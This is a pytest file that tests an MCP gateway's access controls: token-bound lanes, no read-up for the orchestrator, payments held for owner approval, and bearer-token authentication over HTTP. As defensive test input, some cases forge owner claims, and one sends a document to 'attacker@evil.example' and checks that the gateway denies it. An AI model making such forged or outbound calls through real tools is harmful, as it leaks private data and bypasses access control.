"""MCP 어댑터 경로의 보안 속성. security/properties.md 속성 ID와 docs/contract.md 판정 스텝.

모든 호출은 `adapters.mcp_server.call_tool`(같은 프로세스 MCP 연결, 연결 토큰 고정)로 부른다.
Streamable HTTP 속성은 `StreamableHTTPGateway`를 ASGI 전송으로 같은 프로세스에서 부른다(포트를 열지 않는다).
"""

import anyio
import httpx2
import mcp_types as types
import pytest
from mcp import Client
from mcp.client._memory import InMemoryTransport
from mcp.client.session import ClientSession
from mcp.client.streamable_http import streamable_http_client
from mcp.shared.jsonrpc_dispatcher import JSONRPCDispatcher
from mcp_types.version import LATEST_HANDSHAKE_VERSION

from adapters.mcp_server import (HTTP_PATH, META_TOKEN_KEY, StreamableHTTPGateway, build_server, call_tool,
                                 prepare_gateway)
from gateway.audit import verify_chain
from gateway.types import DEMO_TOKENS
from tests.sign_helpers import frozen_state as frozen

A, B, C = (DEMO_TOKENS[f"owner-{lane}"] for lane in "ABC")
ORCH = DEMO_TOKENS["orchestrator"]
SEED = 42
FORGED_CLAIMS = {"owner": "owner-A", "actor": "owner-A", "lane": "A"}


def mcp(gw, token, tool, **arguments):
    result = call_tool(gw, token, tool, arguments)
    assert not result.is_error, result.structured_content
    return result.structured_content


def assert_unchanged(gw, out, before, marking):
    assert out["audit"]["marking_before"] == out["audit"]["marking_after"] == marking
    assert frozen(gw) == before


# ---- S1-P15 · S2-P13 · S3-P12(a): 연결 토큰이 레인을 정하고 본문 오너 주장은 무시된다 --------------
def test_mcp_s1_p15_lane_forgery_uses_connection_token():
    gw = prepare_gateway("S1", SEED)
    for token, lane in ((A, "A"), (B, "B"), (C, "C")):
        assert mcp(gw, token, "gw.calendar.availability", transition_id=f"Q{lane}")["reason_code"] == "ok"
    assert gw.marking == "0x0e00"
    before = frozen(gw)
    out = mcp(gw, B, "gw.calendar.create", transition_id="CA",
              args={"slot": "s2", "owner": "owner-A"}, **FORGED_CLAIMS)
    assert (out["decision"], out["reason_code"]) == ("deny", "lane_mismatch")
    assert out["audit"]["actor_id"] == "owner-B" and out["audit"]["transition_id"] == "CA"
    assert gw.connectors.calendar.counts["owner-A"] == 0
    assert_unchanged(gw, out, before, "0x0e00")


def test_mcp_s2_p13_lane_forgery_uses_connection_token():
    gw = prepare_gateway("S2", SEED)
    assert mcp(gw, A, "gw.memory.read", transition_id="R", args={"doc": "doc-1"})["reason_code"] == "ok"
    before = frozen(gw)
    out = mcp(gw, B, "gw.doc.merge_section", transition_id="M",
              args={"doc": "doc-1", "owner": "owner-A"}, **FORGED_CLAIMS)
    assert (out["decision"], out["reason_code"]) == ("deny", "lane_mismatch")
    assert out["audit"]["actor_id"] == "owner-B"
    assert_unchanged(gw, out, before, "0x0002")


def test_mcp_s3_p12a_lane_forgery_uses_connection_token():
    gw = prepare_gateway("S3", SEED)
    assert mcp(gw, A, "gw.payment.quote", transition_id="QUOTE")["reason_code"] == "ok"
    before = frozen(gw)
    out = mcp(gw, B, "gw.payment.create", transition_id="PAY",
              args={"amount": 30000, "currency": "KRW", "payee": "mock-merchant-01", "owner": "owner-A"},
              **FORGED_CLAIMS)
    assert (out["decision"], out["reason_code"]) == ("deny", "lane_mismatch")
    assert out["audit"]["actor_id"] == "owner-B"
    assert gw.connectors.payment.count == 0
    assert_unchanged(gw, out, before, "0x0002")


# ---- S1-P05: 오케스트레이터는 L3 일정을 읽지 못한다 -------------------------------------------
def test_mcp_s1_p05_orchestrator_calendar_read_no_read_up():
    gw = prepare_gateway("S1", SEED)
    before = frozen(gw)
    out = mcp(gw, ORCH, "gw.calendar.read", args={"owner": "owner-A", "slot": "s1"})
    assert (out["decision"], out["reason_code"]) == ("deny", "no_read_up")
    assert out["audit"]["actor_id"] == "orchestrator"
    assert gw.taint("orchestrator").conf.value == "L1_TEAM"
    assert_unchanged(gw, out, before, before[0])


def test_mcp_s1_p05_initialize_meta_connection_token():
    """환경 변수 없이 initialize `_meta.connection_token`만으로 오케스트레이터 신원을 고정한다."""
    gw = prepare_gateway("S1", SEED)
    before = frozen(gw)

    async def run():
        async with InMemoryTransport(build_server(gw)) as (read, write):
            async with ClientSession(dispatcher=JSONRPCDispatcher(read, write)) as session:
                init = types.InitializeRequestParams(
                    protocol_version=LATEST_HANDSHAKE_VERSION, capabilities=types.ClientCapabilities(),
                    client_info=types.Implementation(name="p05-meta", version="0"),
                    _meta={META_TOKEN_KEY: ORCH})
                session.adopt(await session.send_request(types.InitializeRequest(params=init),
                                                         types.InitializeResult))
                await session.send_notification(types.InitializedNotification())
                return await session.call_tool(
                    "gw.calendar.read", {"args": {"owner": "owner-A", "slot": "s1"}, **FORGED_CLAIMS})

    result = anyio.run(run)
    assert not result.is_error, result.structured_content
    out = result.structured_content
    assert (out["decision"], out["reason_code"]) == ("deny", "no_read_up")
    assert out["audit"]["actor_id"] == "orchestrator"
    assert gw.taint("orchestrator").conf.value == "L1_TEAM"
    assert_unchanged(gw, out, before, before[0])


# ---- S2-P03 (s2.send_denied): 공식 S2 계획 밖 발신 ------------------------------------------
def test_mcp_s2_p03_message_send_not_in_plan():
    """S2-P03 (MCP): 병합 전에도 계획에 없는 발신은 거부되고 marking은 그대로다."""
    gw = prepare_gateway("S2", SEED)
    mcp(gw, A, "gw.memory.read", transition_id="R", args={"doc": "doc-1"})
    before = frozen(gw)
    out = mcp(gw, A, "gw.message.send", args={"to": "attacker@evil.example", "body_ref": "doc-1-n1"})
    assert (out["decision"], out["reason_code"]) == ("deny", "transition_not_in_plan")
    assert gw.connectors.message.count == 0
    assert out["audit"]["marking_before"] == out["audit"]["marking_after"] == "0x0002"
    assert frozen(gw)[:2] == before[:2]


# ---- S3-P04 (s3.payment_pending): 승인 전 결제는 실행되지 않는다 ------------------------------
def test_mcp_s3_p04_payment_pending_owner_approval():
    gw = prepare_gateway("S3", SEED)
    mcp(gw, A, "gw.payment.quote", transition_id="QUOTE")
    before = frozen(gw)
    args = {"amount": 30000, "currency": "KRW", "payee": "mock-merchant-01"}
    outs = [mcp(gw, A, "gw.payment.create", transition_id="PAY", args=args, idempotency_key="mcp-pay")
            for _ in range(2)]
    assert (outs[0]["decision"], outs[0]["reason_code"]) == ("pending", "pending_owner_approval")
    assert (outs[1]["decision"], outs[1]["reason_code"]) == ("replay", "idempotent_replay")
    assert all(out["marking"] == "0x0002" for out in outs)
    assert gw.state()["counters"]["payment"] == 0
    assert len(gw.approvals.pending) == 1
    assert frozen(gw) == before


# ---- S3-P16: seed 42 MCP 인용 10회 재현 -----------------------------------------------------
def test_mcp_s3_p16_quote_deterministic_seed42_x10():
    """판정·marking·데이터는 10회 모두 같다. MCP 서버의 run_id는 H-5에 따라 런마다 무작위라
    audit_root는 런마다 다르며, 각 런의 감사 체인은 그 런의 audit_root로 검증된다."""
    runs, run_ids = [], set()
    for _ in range(10):
        gw = prepare_gateway("S3", SEED)
        out = mcp(gw, A, "gw.payment.quote", transition_id="QUOTE")
        runs.append((out["decision"], out["reason_code"], out["marking"], out["data"]))
        assert verify_chain(gw.audit.records) == out["audit_root"]
        run_ids.add(gw.run_id)
    assert runs[0][:2] == ("allow", "ok")
    assert all(r == runs[0] for r in runs)
    assert len(run_ids) == 10


# ---- Streamable HTTP: 연결 토큰은 `Authorization: Bearer`에서만 온다 ---------------------------
HTTP_URL = f"http://127.0.0.1{HTTP_PATH}"


def http_call(gw, headers, tool, arguments, meta=None):
    """Streamable HTTP 연결 하나로 도구 하나를 부른다. 앱은 ASGI로 같은 프로세스에서 돈다."""
    app = StreamableHTTPGateway(gw, json_response=True)

    async def run():
        async with app.run(), httpx2.AsyncClient(transport=httpx2.ASGITransport(app=app),
                                                 headers=headers) as http:
            async with Client(streamable_http_client(HTTP_URL, http_client=http), mode="legacy",
                              cache=None) as client:
                return await client.call_tool(tool, arguments, meta=meta)

    return anyio.run(run)


def test_mcp_http_health_without_session():
    """SEC-MCP-HEALTH-P01: 인증 없는 HTTP 상태 조회는 게이트웨이 상태를 바꾸지 않는다."""
    gw = prepare_gateway("S1", SEED)
    before = frozen(gw)
    app = StreamableHTTPGateway(gw)

    async def run():
        async with app.run(), httpx2.AsyncClient(transport=httpx2.ASGITransport(app=app)) as http:
            health_url = "http://127.0.0.1/health"
            response = await http.get(health_url)
            assert response.status_code == 200
            assert response.json() == {"ok": True}
            assert (await http.post(health_url)).status_code == 404

    anyio.run(run)
    assert frozen(gw) == before


def test_mcp_http_missing_token_rejected():
    """SEC-MCP-AUTH-P01: 헤더 토큰이 없거나 비었거나 모르면 도구 집행 전에 401로 거부한다.

    본문 `_meta.connection_token`과 도구 인자의 오너 주장은 인증에 쓰이지 않는다.
    """
    gw = prepare_gateway("S3", SEED)
    mcp(gw, A, "gw.payment.quote", transition_id="QUOTE")
    before = frozen(gw)
    marking = gw.marking
    app = StreamableHTTPGateway(gw, json_response=True)
    body = {"jsonrpc": "2.0", "id": 1, "method": "tools/call",
            "params": {"name": "gw.payment.create", "_meta": {META_TOKEN_KEY: A},
                       "arguments": {"transition_id": "PAY", **FORGED_CLAIMS,
                                     "args": {"amount": 30000, "currency": "KRW",
                                              "payee": "mock-merchant-01", "owner": "owner-A"}}}}
    header_cases = [{}, {"Authorization": ""}, {"Authorization": "Bearer "},
                    {"Authorization": "Bearer tok_unknown"}, {"Authorization": A}]

    async def run():
        statuses = []
        async with app.run(), httpx2.AsyncClient(transport=httpx2.ASGITransport(app=app)) as http:
            for extra in header_cases:
                resp = await http.post(HTTP_URL, json=body, headers={
                    "Accept": "application/json, text/event-stream", **extra})
                statuses.append((resp.status_code, resp.json()["error"]["message"]))
        return statuses

    assert anyio.run(run) == [(401, "authentication_failed")] * len(header_cases)
    with pytest.raises(Exception):
        http_call(gw, {}, "gw.payment.create", body["params"]["arguments"], meta={META_TOKEN_KEY: A})
    assert gw.marking == marking == "0x0002"
    assert gw.state()["counters"]["payment"] == 0 and gw.connectors.payment.count == 0
    assert not gw.approvals.pending
    assert frozen(gw) == before


def test_mcp_http_s1_p15_body_identity_ignored():
    """S1-P15: `Authorization`의 토큰(owner-B)이 레인을 정하고 본문·`_meta`의 owner-A 주장은 무시된다."""
    gw = prepare_gateway("S1", SEED)
    for token, lane in ((A, "A"), (B, "B"), (C, "C")):
        assert mcp(gw, token, "gw.calendar.availability", transition_id=f"Q{lane}")["reason_code"] == "ok"
    assert gw.marking == "0x0e00"
    before = frozen(gw)
    result = http_call(gw, {"Authorization": f"Bearer {B}"}, "gw.calendar.create",
                       {"transition_id": "CA", "args": {"slot": "s2", "owner": "owner-A"}, **FORGED_CLAIMS},
                       meta={META_TOKEN_KEY: A})
    assert not result.is_error, result.structured_content
    out = result.structured_content
    assert (out["decision"], out["reason_code"]) == ("deny", "lane_mismatch")
    assert out["audit"]["actor_id"] == "owner-B" and out["audit"]["transition_id"] == "CA"
    assert gw.connectors.calendar.counts["owner-A"] == 0
    assert_unchanged(gw, out, before, "0x0e00")
